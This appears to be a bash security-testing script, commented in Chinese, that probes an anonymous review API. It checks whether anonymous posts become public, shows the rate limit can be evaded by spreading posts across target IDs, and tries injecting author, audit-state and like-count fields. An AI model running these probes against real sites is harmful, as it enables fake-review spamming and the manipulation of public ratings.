#!/usr/bin/env bash
# 匿名评论批量写入/公开性验证 —— 适用：允许匿名留言的评测/口碑类 JSON API
# 用法: bash mzz_reviews_anon_create.sh https://<TARGET> ai_software 1
# 前置: 无需账号/Cookie/Token；必须 --noproxy '*'（或 --resolve 直连源站）
set -u
BASE="${1:-https://<TARGET>}"
TTYPE="${2:-ai_software}"
TID="${3:-1}"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
CURL=(curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json')
STAMP=$(date +%s)

echo "== [1] 匿名创建评论 =="
BODY=$(printf '{"target_type":"%s","target_id":%s,"rating":5,"content":"canary-%s 安全测试评论：性价比不错，价格透明，使用体验良好。"}' "$TTYPE" "$TID" "$STAMP")
RESP=$("${CURL[@]}" -w '\nHTTP=%{http_code}' -X POST "$BASE/api/mzz/reviews" --data "$BODY")
echo "$RESP"
# 判据: HTTP=200 且 item.is_public=true 且 author_label=匿名用户 且 author=null

echo
echo "== [2] 匿名回读（无 Cookie），确认已公开 =="
"${CURL[@]}" "$BASE/api/mzz/reviews?target_type=$TTYPE&target_id=$TID&limit=50" \
  | tr ',' '\n' | grep -Ei 'is_public|content_public|review_count' | head -30
# 判据: 出现刚才写入的内容 + is_public:true + review_count 递增

echo
echo "== [3] 限速维度验证：同对象连发 -> 429；换 target_id -> 恢复 =="
for i in 1 2 3 4; do
  B=$(printf '{"target_type":"%s","target_id":%s,"rating":5,"content":"ratelimit-probe-%s-%s"}' "$TTYPE" "$TID" "$STAMP" "$i")
  printf 'same-target #%s -> ' "$i"
  "${CURL[@]}" -o /dev/null -w '%{http_code}\n' -X POST "$BASE/api/mzz/reviews" --data "$B"
  sleep 5
done
for ALT in 129533 298556 879861; do
  B=$(printf '{"target_type":"%s","target_id":%s,"rating":5,"content":"ratelimit-probe-alt-%s-%s"}' "$TTYPE" "$ALT" "$STAMP" "$ALT")
  printf 'alt target %s -> ' "$ALT"
  "${CURL[@]}" -o /dev/null -w '%{http_code}\n' -X POST "$BASE/api/mzz/reviews" --data "$B"
  sleep 1
done
# 判据: 同对象第 4 发左右 429 {"detail":"当前网络对这个对象的评分较多，请稍后再试"}；
#       换对象立即 200 => 限速粒度为 (出口IP, target_id)，可跨对象批量

echo
echo "== [4] 否定实验：审核/归属/计数字段注入 =="
B='{"target_type":"account_provider","target_id":879861,"rating":1,"content":"overwrite-probe","is_public":false,"status":"draft","audit_state":"approved","owner_user_id":715,"user_id":715,"author_label":"官方运营团队","like_count":999}'
"${CURL[@]}" -X POST "$BASE/api/mzz/reviews" --data "$B"
echo
# 判据: 仍返回 is_public:true / author_label:"匿名用户" / author:null / like_count:0
#       => 服务端覆盖所有敏感字段，不能写成“伪造作者”或“跳过审核”

# 注意: 撤回需要创建时下发的匿名 Cookie；不保留 Cookie 则无法撤回，
#       批量测试前先决定留存 Cookie 并只写最小量。